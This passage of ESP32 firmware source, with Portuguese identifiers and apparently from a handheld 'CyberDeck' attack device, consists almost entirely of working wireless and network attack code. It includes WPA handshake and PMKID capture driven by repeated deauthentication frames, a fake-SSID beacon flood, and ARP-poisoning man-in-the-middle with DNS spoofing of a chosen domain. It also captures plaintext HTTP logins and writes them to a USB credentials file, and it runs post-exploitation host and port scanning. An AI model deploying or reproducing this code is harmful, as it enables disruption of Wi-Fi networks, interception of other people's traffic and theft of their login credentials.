  if (hsModo != CAPTURA_PMKID || !wifiAtivo) return;
  bool recebido;
  portENTER_CRITICAL(&hsMux); recebido = pmkidRecebido; pmkidRecebido = false; portEXIT_CRITICAL(&hsMux);
  if (recebido) pmkidFluxo.recebeuPmkid();
  uint8_t resposta[36]; uint8_t nResposta;
  portENTER_CRITICAL(&hsMux);
  nResposta = pmkidRespostaLen;
  if (nResposta) { memcpy(resposta, pmkidResposta, nResposta); pmkidRespostaLen = 0; }
  portEXIT_CRITICAL(&hsMux);
  wifia::PmkidAcao acao = nResposta ? pmkidFluxo.recebe(resposta, nResposta, wifimac::atual, wifiAlvoBssid, agora) : pmkidFluxo.passo(agora);
  if (acao != wifia::PMKID_ACAO_NENHUMA) pmkidEnvia(acao);
  if (pmkidFluxo.estado == wifia::PMKID_FALHOU) {
    paraWifiAtaque(); wifiErro = 5; eventoLog("Captura: PMKID ativo sem resposta apos %u tentativas", (unsigned)pmkidFluxo.tentativa);
    if (atual == WIFI_PMKID) redesenha(TUDO);
  }
}
static void cuidaWifiAtaque() {
  cuidaDeauthDireto();
  cuidaPmkid(millis());
  portENTER_CRITICAL(&hsMux); uint16_t erroDados = hsErroDados; portEXIT_CRITICAL(&hsMux);
  if (erroDados && !hsErroDadosMostrado) {
    hsErroDadosMostrado = true;
    eventoLog("Captura: erro: EAPOL %u bytes excede %u; quadro descartado", (unsigned)erroDados, (unsigned)HS_MAX_DADOS);
  }
  if (wifiAtaque == WA_HANDSHAKE && wifiAtivo) {
    uint32_t m = millis();
    portENTER_CRITICAL(&hsMux);
    uint8_t mask = wifia::mascaraHandshake(hsProg, wifia::PROGRESSO_CLIENTES);
    uint16_t wmask = wifia::mascaraWps(hsWpsProg, wifia::PROGRESSO_CLIENTES);
    bool wpaPronto = wifia::prontoHandshake(hsProg, wifia::PROGRESSO_CLIENTES);
    uint32_t wps = hsWps, descartados = hsDescartados; bool fim = hsConcluido; portEXIT_CRITICAL(&hsMux);
    if ((mask & 3) != (hsLogMask & 3)) eventoLog("Captura: M1=%s M2=%s", mask & 1 ? "sim" : "nao", mask & 2 ? "sim" : "nao");
    if (wps != hsLogWps) eventoLog("Captura: %lu quadros WPS", (unsigned long)wps);
    if ((wmask & 1) && !(hsLogWpsMask & 1)) eventoLog("Captura: WPS M1 recebido");
    if ((wmask & 2) && !(hsLogWpsMask & 2)) eventoLog("Captura: WPS M2 recebido; Pixie ainda exige M3 e AuthKey");
    if ((wmask & 4) && !(hsLogWpsMask & 4)) eventoLog("Captura: WPS M3/E-Hash recebidos; AuthKey nao vem na captura");
    if (descartados != hsLogDescartados) eventoLog("Captura: fila cheia; %lu quadros descartados", (unsigned long)descartados);
    hsLogMask = mask; hsLogWps = wps; hsLogWpsMask = wmask; hsLogDescartados = descartados;
    if (wifiAlvoOk && wifiAlvoWps && !fim && !wmask && !hsSemWpsAviso && m - hsInicio >= 10000) {
      hsSemWpsAviso = true; eventoLog("Captura: sem resposta WPS; confira alvo e sinal");
    }
    if (hsModo == CAPTURA_PMKID) {
      if (fim) {
        if (!hsAutoFim) { hsAutoFim = m + 500; eventoLog("Captura: PMKID recebido do alvo"); }
        else if ((int32_t)(m - hsAutoFim) >= 0) {
          eventoLog("Captura: concluida; salvando no pendrive"); paraWifiAtaque();
          if (atual == WIFI_PMKID) redesenha(TUDO); return;
        }
      }
    } else if (wifiAlvoOk) {                                    // captura ativa: deauth periodico ate completar
      if (!fim && hsAutoDeauth < 40 && (int32_t)(m - hsAutoProx) >= 0) {
        uint8_t p[26], dst[6]; memset(dst, 0xFF, 6);
        size_t n = wifia::montaDeauth(p, dst, wifiAlvoBssid);
        if (n) esp_wifi_80211_tx(WIFI_IF_STA, p, n, true);
        hsAutoDeauth++; hsAutoProx = m + 400;
      } else if (fim) {
        if (!hsAutoFim) { hsAutoFim = m + 500; eventoLog("Captura: completa (%s)", wpaPronto ? "WPA M1+M2" : "PMKID"); }
        else if ((int32_t)(m - hsAutoFim) >= 0) {
          eventoLog("Captura: concluida; salvando no pendrive");
          paraWifiAtaque();
          if (atual == WIFI_HANDSHAKE) redesenha(TUDO);
          return;
        }
      }
    } else if (fim) { hsConcluido = true; }
  }
  if (hsSujo) { hsSujo = false; if (atual == WIFI_HANDSHAKE || atual == WIFI_PMKID) redesenha(CORPO); }
  if (!wifiAtivo) return;
  uint32_t m = millis();
  if (wifiAtaque == WA_BEACON) {
    if ((int32_t)(m - wifiProx) >= 0) {
      wifiProx = m + 12;
      static const char *N[] = {"Wi-Fi Livre", "Cafe CyberDeck", "Aeroporto", "Hotel", "Shopping", "Rede Visitante", "CyberDeck Lab", "Internet"};
      char ssid[33]; snprintf(ssid, sizeof ssid, "%s %u", N[wifiTotal % 8], (unsigned)((wifiTotal / 8) % 100));
      uint8_t bssid[6] = {0x02, 0x43, 0x44, 0x00, (uint8_t)(wifiTotal >> 8), (uint8_t)wifiTotal};
      uint8_t frame[96];
      size_t n = wifia::montaBeacon(frame, sizeof frame, ssid, bssid, wifiCanal, (uint16_t)(wifiTotal & 0x0FFF));
      if (n) {
        esp_err_t r = esp_wifi_80211_tx(WIFI_IF_STA, frame, n, true);
        if (r != ESP_OK) wifiErro = (int)r;
      }
      snprintf(wifiUltSsid, sizeof wifiUltSsid, "%s", ssid);
      wifiTotal++;
      if (atual == WIFI_BEACON && wifiTotal % 12 == 0) redesenha(CORPO);
    }
    if ((int32_t)(m - wifiCanalTroca) >= 0) {
      wifiCanal = (uint8_t)(wifiCanal % 13 + 1); esp_wifi_set_channel(wifiCanal, WIFI_SECOND_CHAN_NONE); wifiCanalTroca = m + 700;
    }
  } else if (wifiAtaque == WA_PROBES || wifiAtaque == WA_HANDSHAKE) {
    if (!(wifiAtaque == WA_HANDSHAKE && wifiAlvoOk) && (int32_t)(m - wifiCanalTroca) >= 0) {
      wifiCanal = (uint8_t)(wifiCanal % 13 + 1); esp_wifi_set_channel(wifiCanal, WIFI_SECOND_CHAN_NONE); wifiCanalTroca = m + 300;
    }
    if (atual == WIFI_PROBES && m % 250 < 4) redesenha(CORPO);
    if (atual == WIFI_HANDSHAKE || atual == WIFI_PMKID) { if (m % 500 < 4) redesenha(CORPO); }
  }
}

// ---------- conectar Wi-Fi (STA) com credencial capturada ou digitada na tela
static void paraVarreduraBle();
static void paraSpamBle();

// ---------- MITM IPv4 na STA conectada: ARP bidirecional + DNS seletivo
static const uint8_t MITM_FILA_N = 8;
static const uint16_t MITM_PKT_MAX = 1600;
static const uint32_t MITM_DRENA_US = 4000, MITM_UI_MS = 250;
struct MitmPacote { uint16_t n; uint8_t dados[MITM_PKT_MAX]; };
static MitmPacote *mitmFila = nullptr;
static uint8_t mitmFilaIni = 0, mitmFilaN = 0;
static portMUX_TYPE mitmMux = portMUX_INITIALIZER_UNLOCKED;
static esp_netif_t *mitmNetif = nullptr;
static uint8_t mitmNossoMac[6], mitmAlvoMac[6], mitmGwMac[6];
static uint8_t mitmLocal[4], mitmAlvo[4], mitmGateway[4], mitmMascara[4], mitmIpFalso[4];
static uint32_t mitmProximo = 0, mitmInicio = 0, mitmUiProx = 0;

static esp_err_t mitmRx(void *buffer, uint16_t len, void *eb) {
  if (!buffer || !eb) return ESP_ERR_INVALID_ARG;
  if (len < 14) { esp_wifi_internal_free_rx_buffer(eb); return ESP_ERR_INVALID_ARG; }
  bool nosso = !memcmp(buffer, mitmNossoMac, 6);
  if (nosso && len >= 42 && remitm::rd16((const uint8_t *)buffer + 12) == 0x0806) {
    uint8_t mac[6], ip[4];
    if (remitm::analisaArp((const uint8_t *)buffer, len, mac, ip) && remitm::aprendeMacPermitido(mitmEstado == MITM_RESOLVENDO, mac, mitmNossoMac)) {
      portENTER_CRITICAL(&mitmMux);
      if (!memcmp(ip, mitmAlvo, 4)) { memcpy(mitmAlvoMac, mac, 6); mitmTemAlvo = true; mitmSujo = true; }
      if (!memcmp(ip, mitmGateway, 4)) { memcpy(mitmGwMac, mac, 6); mitmTemGw = true; mitmSujo = true; }
      portEXIT_CRITICAL(&mitmMux);
    }
  }
  bool intercepta = false;
  if (nosso && mitmEstado == MITM_ATIVO && len >= 34 && remitm::rd16((const uint8_t *)buffer + 12) == 0x0800) {
    const uint8_t *p = (const uint8_t *)buffer;
    bool saida = !memcmp(p + 26, mitmAlvo, 4) && memcmp(p + 30, mitmLocal, 4);
    bool entrada = !memcmp(p + 30, mitmAlvo, 4) && !memcmp(p + 6, mitmGwMac, 6);
    intercepta = saida || entrada;
  }
  if (!intercepta) {
    portENTER_CRITICAL(&mitmMux); esp_netif_t *netif = mitmNetif; portEXIT_CRITICAL(&mitmMux);
    if (netif) return esp_netif_receive(netif, buffer, len, eb);
    esp_wifi_internal_free_rx_buffer(eb); return ESP_ERR_INVALID_STATE;
  }
  portENTER_CRITICAL(&mitmMux);
  if (mitmFila && mitmFilaN < MITM_FILA_N && len <= MITM_PKT_MAX) {
    MitmPacote &p = mitmFila[(mitmFilaIni + mitmFilaN) % MITM_FILA_N]; p.n = len; memcpy(p.dados, buffer, len); mitmFilaN++;
  } else { mitmDescartados++; mitmSujo = true; }
  portEXIT_CRITICAL(&mitmMux);
  esp_wifi_internal_free_rx_buffer(eb);
  return ESP_OK;
}
static void mitmTx(uint8_t *f, size_t n) {
  int r = esp_wifi_internal_tx(WIFI_IF_STA, f, (uint16_t)n);
  if (r == ESP_OK) mitmEnviados++; else { mitmDescartados++; mitmErro = 6; }
  mitmSujo = true;
}
static void mitmRedesenha(bool forcar = false) {
  if (!mitmSujo || atual != REDE_MITM_ATIVO) return;
  uint32_t agora = millis();
  if (!forcar && (int32_t)(agora - mitmUiProx) < 0) return;
  mitmSujo = false; mitmUiProx = agora + MITM_UI_MS; redesenha(CORPO);
}
static void mitmPedidoMac(const uint8_t ip[4]) {
  uint8_t f[42]; remitm::montaArp(f, sizeof f, mitmGwMac, mitmNossoMac, mitmLocal, mitmGwMac, ip, true); mitmTx(f, sizeof f);
}
static void mitmVeneno() {
  uint8_t f[42];
  remitm::montaArp(f, sizeof f, mitmAlvoMac, mitmNossoMac, mitmGateway, mitmAlvoMac, mitmAlvo); mitmTx(f, sizeof f);
  remitm::montaArp(f, sizeof f, mitmGwMac, mitmNossoMac, mitmAlvo, mitmGwMac, mitmGateway); mitmTx(f, sizeof f);
}
static void mitmRestauracao() {
  uint8_t f[42];
  remitm::montaArp(f, sizeof f, mitmAlvoMac, mitmGwMac, mitmGateway, mitmAlvoMac, mitmAlvo); memcpy(f + 6, mitmNossoMac, 6); mitmTx(f, sizeof f);
  remitm::montaArp(f, sizeof f, mitmGwMac, mitmAlvoMac, mitmAlvo, mitmGwMac, mitmGateway); memcpy(f + 6, mitmNossoMac, 6); mitmTx(f, sizeof f);
}
static const char *mitmErroTexto() {
  switch (mitmErro) {
    case 1: return "informe um IPv4 válido para o aparelho alvo";
    case 2: return "alvo fora da rede local";
    case 3: return "memória insuficiente; tente de novo";
    case 4: return "não foi possível iniciar o MITM";
    case 5: return "alvo ou gateway não respondeu";
    case 6: return "falha ao transmitir; tente de novo";
    case 7: return "A conexão Wi-Fi caiu.";
    case 8: return "informe um endereço falso válido";
    case 9: return "informe um domínio válido";
    case 10: return "gateway inválido; verifique a conexão";
    case 11: return "o alvo não pode ser o gateway";
    case 12: return "o alvo não pode ser este aparelho";
    default: return "revise os dados e a conexão";
  }
}
static bool mitmValida() {
  if (!wifiConectado()) { mitmErro = 7; return false; }
  if (!remitm::textoIp(mitmAlvoTxt, mitmAlvo) || !remitm::ipUnicast(mitmAlvo)) { mitmErro = 1; return false; }
  if (!remitm::textoIp(mitmIpTxt, mitmIpFalso) || !remitm::ipUnicast(mitmIpFalso)) { mitmErro = 8; return false; }
  if (!remitm::normalizaDominio(mitmDominio)) { mitmErro = 9; return false; }
  IPAddress a = WiFi.localIP(), g = WiFi.gatewayIP(), m = WiFi.subnetMask();
  for (uint8_t i = 0; i < 4; i++) { mitmLocal[i] = a[i]; mitmGateway[i] = g[i]; mitmMascara[i] = m[i]; }
  if (!remitm::ipUnicast(mitmGateway)) { mitmErro = 10; return false; }
  if (!remitm::mesmaSubrede(mitmAlvo, mitmLocal, mitmMascara)) { mitmErro = 2; return false; }
  if (!memcmp(mitmAlvo, mitmGateway, 4)) { mitmErro = 11; return false; }
  if (!memcmp(mitmAlvo, mitmLocal, 4)) { mitmErro = 12; return false; }
  return true;
}
static bool iniciaMitm() {
  mitmErro = 0; mitmSujo = true; mitmHttp = mitmCreds = 0; mitmUltDns[0] = mitmUltHttp[0] = 0;
  mitmPosAtiva = false; mitmParadaPreparada = false;
  if (!mitmValida()) return false;
  redeserv::descarta(); redehttp::descarta(); redemon::descarta(); if (reconRodando()) reconEncerra(false);
  if (esp_wifi_get_mac(WIFI_IF_STA, mitmNossoMac) != ESP_OK) { mitmErro = 4; return false; }
  mitmFila = (MitmPacote *)ps_malloc(sizeof(MitmPacote) * MITM_FILA_N);
  mitmNetif = esp_netif_get_handle_from_ifkey("WIFI_STA_DEF");
  if (!mitmFila || !mitmNetif) { free(mitmFila); mitmFila = nullptr; mitmNetif = nullptr; mitmErro = 3; return false; }
  mitmFilaIni = mitmFilaN = 0; mitmTemAlvo = mitmTemGw = false;
  mitmEnviados = mitmDescartados = mitmDns = mitmDnsFalsos = 0;
  if (mitmDnsBuf) { free(mitmDnsBuf); mitmDnsBuf = nullptr; }
  mitmDnsLen = 0;
  mitmDnsBuf = (char *)ps_malloc(2048);
  if (!mitmDnsBuf) { free(mitmFila); mitmFila = nullptr; mitmNetif = nullptr; mitmErro = 3; return false; }
  if (esp_wifi_internal_reg_rxcb(WIFI_IF_STA, mitmRx) != ESP_OK) {
    free(mitmFila); mitmFila = nullptr; free(mitmDnsBuf); mitmDnsBuf = nullptr; mitmNetif = nullptr; mitmErro = 4; return false;
  }
  mitmEstado = MITM_RESOLVENDO; mitmInicio = millis(); mitmProximo = 0; mitmUiProx = 0; mitmConfirma = false;
  return true;
}
static void mitmPreparaParada() {
  if (mitmParadaPreparada) return;
  mitmParadaPreparada = true;
  bool guarda = mitmEnviados || mitmDns || mitmHttp;
  if (guarda && mitmDnsBuf && mitmDnsLen) {
    if (mitmDnsPend) free(mitmDnsPend);
    mitmDnsPend = mitmDnsBuf; mitmDnsPendLen = mitmDnsLen; mitmDnsBuf = nullptr; mitmDnsLen = 0;
  } else if (mitmDnsBuf) { free(mitmDnsBuf); mitmDnsBuf = nullptr; mitmDnsLen = 0; }
  if (guarda) {
    mitmEtapa = 0; mitmResumoPend = true; mitmResumoMostra = true; mitmResumoErro[0] = 0; mitmResumoProx = millis() + 150;
    mitmResumoTx = mitmEnviados; mitmResumoDesc = mitmDescartados; mitmResumoDns = mitmDns;
    mitmResumoFalsos = mitmDnsFalsos; mitmResumoHttp = mitmHttp; mitmResumoCreds = mitmCreds;
    snprintf(mitmResumoAlvo, sizeof mitmResumoAlvo, "%s", mitmAlvoTxt);
    snprintf(mitmResumoDom, sizeof mitmResumoDom, "%s", mitmDominio);
  }
}
static void mitmLimpa() {
  if (mitmNetif) {
    wifi_netif_driver_t drv = (wifi_netif_driver_t)esp_netif_get_io_driver(mitmNetif);
    if (drv) esp_wifi_register_if_rxcb(drv, esp_netif_receive, mitmNetif);
    else esp_wifi_internal_reg_rxcb(WIFI_IF_STA, nullptr);
  }
  MitmPacote *fila;
  portENTER_CRITICAL(&mitmMux);
  mitmEstado = MITM_PARADO; mitmNetif = nullptr; fila = mitmFila; mitmFila = nullptr; mitmFilaN = 0;
  portEXIT_CRITICAL(&mitmMux);
  free(fila); mitmConfirma = false; mitmSujo = true;
  if (mitmPosAtiva) { mitmPosAtiva = false; Tela destino = mitmPosRestaurar; vai(destino); }
}
static void paraMitm(bool restaurar) {
  if (mitmEstado == MITM_PARADO) return;
  if (mitmEstado == MITM_RESTAURANDO) { if (!restaurar) mitmLimpa(); return; }
  mitmPreparaParada();
  if (restaurar && mitmEstado == MITM_ATIVO && WiFi.status() == WL_CONNECTED && mitmTemAlvo && mitmTemGw) {
    mitmEstado = MITM_RESTAURANDO; mitmRestN = 0; mitmRestProx = millis(); mitmSujo = true; return;
  }
  mitmLimpa();
}
static void mitmRegistraDns(const char *nome, bool falso) {
  if (!mitmDnsBuf || !nome || !nome[0] || mitmDnsLen + 96 >= 2048) return;
  char linha[112];
  int n = snprintf(linha, sizeof linha, "{\"quando\":%lu,\"dominio\":\"%s\",\"falso\":%s}\n",
                   (unsigned long)millis(), nome, falso ? "true" : "false");
  if (n <= 0 || (size_t)n >= sizeof linha || mitmDnsLen + n >= 2048) return;
  memcpy(mitmDnsBuf + mitmDnsLen, linha, (size_t)n); mitmDnsLen = (uint16_t)(mitmDnsLen + n);
}
static void cuidaMitm() {
  if (mitmEstado == MITM_PARADO) {
    mitmRedesenha(true);
    return;
  }
  if (mitmEstado == MITM_RESTAURANDO) {
    if (WiFi.status() != WL_CONNECTED) { mitmLimpa(); return; }
    uint32_t agora = millis();
    if ((int32_t)(agora - mitmRestProx) >= 0) {
      if (mitmRestN < 3) { mitmRestauracao(); mitmRestN++; mitmRestProx = agora + 20; }
      else { mitmLimpa(); return; }
    }
    mitmRedesenha(true);
    return;
  }
  if (WiFi.status() != WL_CONNECTED) { mitmErro = 7; paraMitm(false); return; }
  uint32_t agora = millis();
  if (mitmEstado == MITM_RESOLVENDO) {
    if (mitmTemAlvo && mitmTemGw) { mitmEstado = MITM_ATIVO; mitmProximo = 0; mitmSujo = true; }
    else if (agora - mitmInicio > 5000) { mitmErro = 5; paraMitm(false); return; }
    else if ((int32_t)(agora - mitmProximo) >= 0) {
      if (!mitmTemGw) mitmPedidoMac(mitmGateway); if (!mitmTemAlvo) mitmPedidoMac(mitmAlvo);
      mitmProximo = agora + 500;
    }
  }
  uint8_t pkt[MITM_PKT_MAX]; uint32_t drenagemInicio = micros();
  while (remitm::dentroOrcamento(drenagemInicio, micros(), MITM_DRENA_US)) {
    uint16_t n = 0;
    portENTER_CRITICAL(&mitmMux);
    if (mitmFilaN && mitmFila) {
      MitmPacote &p = mitmFila[mitmFilaIni]; n = p.n; memcpy(pkt, p.dados, n);
      mitmFilaIni = (mitmFilaIni + 1) % MITM_FILA_N; mitmFilaN--;
    }
    portEXIT_CRITICAL(&mitmMux);
    if (!n) break;
    bool saida = !memcmp(pkt + 26, mitmAlvo, 4) && memcmp(pkt + 30, mitmLocal, 4);
    bool entrada = !saida && !memcmp(pkt + 30, mitmAlvo, 4) && !memcmp(pkt + 6, mitmGwMac, 6);
    if (!saida && !entrada) { mitmDescartados++; continue; }
    remitm::Consulta c; char nome[254];
    if (saida && remitm::analisaConsulta(pkt, n, c, nome, sizeof nome)) {
      mitmDns++; snprintf(mitmUltDns, sizeof mitmUltDns, "%s", nome);
      bool falsa = false;
      if (!strcmp(nome, mitmDominio)) {
        uint8_t resp[600]; size_t rn = remitm::respostaDnsA(resp, sizeof resp, pkt, n, c, mitmIpFalso, mitmAlvoMac, mitmNossoMac);
        if (rn) { mitmTx(resp, rn); mitmDnsFalsos++; falsa = true; mitmSujo = true; }
      }
      mitmRegistraDns(nome, falsa);
      if (falsa) continue;
    }
    if (saida && n >= 54) {                              // captura HTTP em texto claro (porta 80)
      remitm::HttpObs ho;
      if (remitm::analisaHttp(pkt, n, ho)) {
        mitmHttp++;
        snprintf(mitmUltHttp, sizeof mitmUltHttp, "%s%s", ho.host, ho.caminho);
        if (ho.login) {
          mitmCreds++;
          guardaCredencialMemoria(wifiSsidAtual()[0] ? wifiSsidAtual() : "mitm", ho.usuario, ho.senha, ho.host, FONTE_MITM, millis(), false);
          eventoLog("MITM: login HTTP capturado em %s", ho.host);
        }
        mitmSujo = true;
      }
    }
    remitm::reescreveEthernet(pkt, n, saida ? mitmGwMac : mitmAlvoMac, mitmNossoMac); mitmTx(pkt, n);
  }
  if (mitmEstado == MITM_ATIVO && (int32_t)(agora - mitmProximo) >= 0) { mitmVeneno(); mitmProximo = agora + 2000; }
  mitmRedesenha();
}

static void cuidaMitmResumo() {                          // grava resumo da sessao MITM em uma sessao USB curta
  if (!mitmResumoPend || (int32_t)(millis() - mitmResumoProx) < 0) return;
  mitmResumoPend = false;
  char linha[256];
  int n = snprintf(linha, sizeof linha, "{\"quando\":%lu,\"alvo\":\"%s\",\"dominio\":\"%s\",\"tx\":%lu,\"descartes\":%lu,\"dns\":%lu,\"dns_falsos\":%lu,\"http\":%lu,\"logins\":%lu}\n",
                   (unsigned long)millis(), mitmResumoAlvo, mitmResumoDom,
                   (unsigned long)mitmResumoTx, (unsigned long)mitmResumoDesc, (unsigned long)mitmResumoDns,
                   (unsigned long)mitmResumoFalsos, (unsigned long)mitmResumoHttp, (unsigned long)mitmResumoCreds);
  if (n <= 0 || (size_t)n >= sizeof linha) {
    snprintf(mitmResumoErro, sizeof mitmResumoErro, "resumo excede o formato");
    if (mitmResumoMostra && atual == REDE_MITM) redesenha(TUDO); return;
  }
  uint16_t credGravadas = 0;
  const char *e = penIniciaSessao();
  if (!e) {
    if (!usbPrepara()) e = "preparo";
    else if (!usbGarantePasta("/cyberdeck/mitm")) e = "pasta";
    else if (!usbAnexa("/cyberdeck/mitm/sessoes.jsonl", linha, n)) e = "escrita";
  }
  if (!e) {
    for (uint8_t i = 0; i < credQtd; i++) {
      Credencial &c = credRing[i];
      if (c.fonte != FONTE_MITM || c.salva) continue;
      size_t cn = credstore::codifica(c, credLinhaPersist, sizeof credLinhaPersist);
      if (!cn || !usbAnexa("/cyberdeck/credenciais/capturas.jsonl", credLinhaPersist, cn)) { e = "credencial"; break; }
      credGravadas |= (uint16_t)(1u << i);
    }
  }
  if (!e && mitmDnsPend && mitmDnsPendLen && !usbAnexa("/cyberdeck/mitm/dns.jsonl", mitmDnsPend, mitmDnsPendLen)) e = "dns";
  e = penTerminaSessao(e);
  if (!e) for (uint8_t i = 0; i < credQtd; i++) if (credGravadas & (1u << i)) credRing[i].salva = true;
  if (mitmDnsPend) { free(mitmDnsPend); mitmDnsPend = nullptr; }
  mitmDnsPendLen = 0;
  if (e) { snprintf(mitmResumoErro, sizeof mitmResumoErro, "falha ao salvar no pendrive: %s", e); eventoLog("MITM: resumo nao salvo (%s)", e); }
  else mitmResumoErro[0] = 0;
  if (mitmResumoMostra && atual == REDE_MITM) redesenha(TUDO);
}

// ---------- reconhecimento pos-exploracao: ARP, portas, HTTP e mDNS
static const uint8_t RECON_MAX = 24, RECON_MDNS_MAX = 12, RECON_POR_PAG = 3;
struct ReconHost { uint8_t ip[4], mac[6]; uint32_t portas; char servidor[24], titulo[44]; };
struct ReconMdns { char nome[72], ip[16]; };
struct ReconDados {
  ReconHost hosts[RECON_MAX];
  ReconMdns mdns[RECON_MDNS_MAX];
  char saida[6144];
};
enum ReconFase : uint8_t { RECON_PARADO, RECON_ARP, RECON_PORTA, RECON_MDNS, RECON_FIM };
static ReconDados *reconD = nullptr;
static ReconFase reconFase = RECON_PARADO;
static uint8_t reconN = 0, reconMdnsN = 0;
static uint8_t reconLocal[4], reconMask[4], reconMac[6];
static uint16_t reconTotal = 0, reconIdx = 0;
static uint32_t reconProx = 0, reconEspera = 0, reconInicio = 0, reconUltDesenho = 0;
static uint8_t reconHostIdx = 0, reconPortaIdx = 0, reconSockEstado = 0;
static int reconSock = -1, reconUdp = -1;
static uint32_t reconSockPrazo = 0;
static char reconHttpReq[160], reconHttpResp[768];
static uint16_t reconHttpRespLen = 0;
static uint32_t reconMdnsFim = 0, reconQueryProx = 0;
static uint8_t reconQueryIdx = 0;
static esp_netif_t *reconNetif = nullptr;
static portMUX_TYPE reconMux = portMUX_INITIALIZER_UNLOCKED;
static bool reconSalvarPend = false, reconSemPendrive = false;
static const char *reconErro = nullptr;
static size_t reconSalvarOff = 0, reconSalvarLen = 0;
static uint32_t reconSalvarProx = 0;
static char reconAutoIp[16] = "";

static bool reconRodando() { return reconFase == RECON_ARP || reconFase == RECON_PORTA || reconFase == RECON_MDNS; }
static uint8_t reconTotalHosts() { return reconN; }
static uint8_t reconEstadoHome() { return reconRodando() ? 1 : reconFase == RECON_FIM ? 3 : reconD ? 2 : 0; }
static bool reconNaSubrede(const uint8_t ip[4]) {
  for (uint8_t i = 0; i < 4; i++) if ((ip[i] & reconMask[i]) != (reconLocal[i] & reconMask[i])) return false;
  return true;
}
static bool reconCopiaHost(uint8_t idx, ReconHost &h) {
  bool ok = false;
  portENTER_CRITICAL(&reconMux);
  if (reconD && idx < reconN) { h = reconD->hosts[idx]; ok = true; }
  portEXIT_CRITICAL(&reconMux);
  return ok;
}
static bool mitmSugereAlvo() {
  if (mitmAlvoTxt[0] || !reconD) return false;
  IPAddress a = WiFi.localIP(), g = WiFi.gatewayIP(), m = WiFi.subnetMask(); uint8_t local[4], gw[4], mask[4];
  for (uint8_t i = 0; i < 4; i++) { local[i] = a[i]; gw[i] = g[i]; mask[i] = m[i]; }
  for (uint8_t i = 0; i < reconN; i++) {
    ReconHost h; if (!reconCopiaHost(i, h) || !remitm::alvoMitmValido(h.ip, local, gw, mask)) continue;
    snprintf(mitmAlvoTxt, sizeof mitmAlvoTxt, "%u.%u.%u.%u", h.ip[0], h.ip[1], h.ip[2], h.ip[3]);
    eventoLog("MITM: alvo sugerido %s", mitmAlvoTxt); return true;
  }
  return false;
}
static void reconLiberaDados() {
  ReconDados *velho;
  portENTER_CRITICAL(&reconMux);
  velho = reconD; reconD = nullptr; reconN = reconMdnsN = 0;
  portEXIT_CRITICAL(&reconMux);
  free(velho);
}
static void reconAddHost(const uint8_t ip[4], const uint8_t mac[6]) {
  if (mac[0] & 1) return;
  portENTER_CRITICAL(&reconMux);
  if (!reconD) { portEXIT_CRITICAL(&reconMux); return; }
  if (reconFase != RECON_PARADO && reconFase != RECON_FIM) {
    bool achou = false;
    for (uint8_t i = 0; i < reconN; i++)
      if (!memcmp(reconD->hosts[i].ip, ip, 4)) { memcpy(reconD->hosts[i].mac, mac, 6); achou = true; break; }
    if (!achou && reconN < RECON_MAX) {
      ReconHost &h = reconD->hosts[reconN];
      memset(&h, 0, sizeof h); memcpy(h.ip, ip, 4); memcpy(h.mac, mac, 6);
      reconN++;
    }
  }
  portEXIT_CRITICAL(&reconMux);
}
static esp_err_t reconRx(void *buffer, uint16_t len, void *eb) {
  if (buffer && len >= 42 && reconRodando()) {
    const uint8_t *p = (const uint8_t *)buffer;
    if (remitm::rd16(p + 12) == 0x0806) {
      uint8_t mac[6], ip[4];
      if (remitm::analisaArp(p, len, mac, ip) && remitm::ipUnicast(ip) && memcmp(ip, reconLocal, 4) && reconNaSubrede(ip))
        reconAddHost(ip, mac);
    }
  }
  if (reconNetif) return esp_netif_receive(reconNetif, buffer, len, eb);
  esp_wifi_internal_free_rx_buffer(eb);
  return ESP_OK;
}
static void reconFechaSocket() {
  if (reconSock >= 0) { close(reconSock); reconSock = -1; }
  reconSockEstado = 0; reconHttpRespLen = 0;
}
static void reconFechaUdp() { if (reconUdp >= 0) { close(reconUdp); reconUdp = -1; } }
static void reconDesregistraRx() {
  if (!reconNetif) return;
  wifi_netif_driver_t drv = (wifi_netif_driver_t)esp_netif_get_io_driver(reconNetif);
  if (drv) esp_wifi_register_if_rxcb(drv, esp_netif_receive, reconNetif);
  else esp_wifi_internal_reg_rxcb(WIFI_IF_STA, nullptr);
  reconNetif = nullptr;
}
static size_t reconJsonStr(char *out, size_t cap, const char *s) {
  if (!out || !cap) return 0;
  size_t o = 0;
  for (; s && *s && o + 1 < cap; s++) { char c = *s; if (c == '"' || c == '\\') c = '\''; out[o++] = c; }
  out[o] = 0; return o;
}
static void reconFlush() {
  if (!reconD) return;
  size_t n = 0; reconD->saida[0] = 0;
  for (uint8_t i = 0; i < reconN; i++) {
    ReconHost h; if (!reconCopiaHost(i, h)) continue;
    char pts[96]; size_t pn = 0;
    for (uint8_t k = 0; k < recon::PORTA_N; k++) if (h.portas & (1u << k)) {
      int w = snprintf(pts + pn, sizeof pts - pn, "%s%u", pn ? "," : "", recon::porta(k));
      if (w <= 0 || pn + (size_t)w >= sizeof pts) break;
      pn += (size_t)w;
    }
    char srv[48], tit[72]; reconJsonStr(srv, sizeof srv, h.servidor); reconJsonStr(tit, sizeof tit, h.titulo);
    int w = snprintf(reconD->saida + n, sizeof(reconD->saida) - n,
      "{\"ip\":\"%u.%u.%u.%u\",\"mac\":\"%02X:%02X:%02X:%02X:%02X:%02X\",\"portas\":[%s],\"server\":\"%s\",\"titulo\":\"%s\"}\n",
      h.ip[0], h.ip[1], h.ip[2], h.ip[3],
      h.mac[0], h.mac[1], h.mac[2], h.mac[3], h.mac[4], h.mac[5], pts, srv, tit);
    if (w <= 0 || n + (size_t)w >= sizeof(reconD->saida)) break;
    n += (size_t)w;
  }
  for (uint8_t i = 0; i < reconMdnsN; i++) {
    char nome[100], nip[32]; reconJsonStr(nome, sizeof nome, reconD->mdns[i].nome); reconJsonStr(nip, sizeof nip, reconD->mdns[i].ip);
    int w = snprintf(reconD->saida + n, sizeof(reconD->saida) - n,
      "{\"tipo\":\"mdns\",\"nome\":\"%s\",\"ip\":\"%s\"}\n", nome, nip);
    if (w <= 0 || n + (size_t)w >= sizeof(reconD->saida)) break;
    n += (size_t)w;
  }
  if (!n) return;
  reconSalvarLen = n; reconSalvarOff = 0; reconSalvarPend = true; reconSalvarProx = millis() + 100;
}
static void cuidaReconSalva() {
  if (!reconSalvarPend || !reconD || (int32_t)(millis() - reconSalvarProx) < 0) return;
  if (reconSalvarOff >= reconSalvarLen) {
    reconSalvarPend = false;
    if (reconFase == RECON_PARADO && !fluxoAlvosRede(atual)) reconLiberaDados();
    if (atual == REDE_RECON) redesenha(TUDO);
    return;
  }
  const char *ini = reconD->saida + reconSalvarOff;
  const char *fim = strchr(ini, '\n');
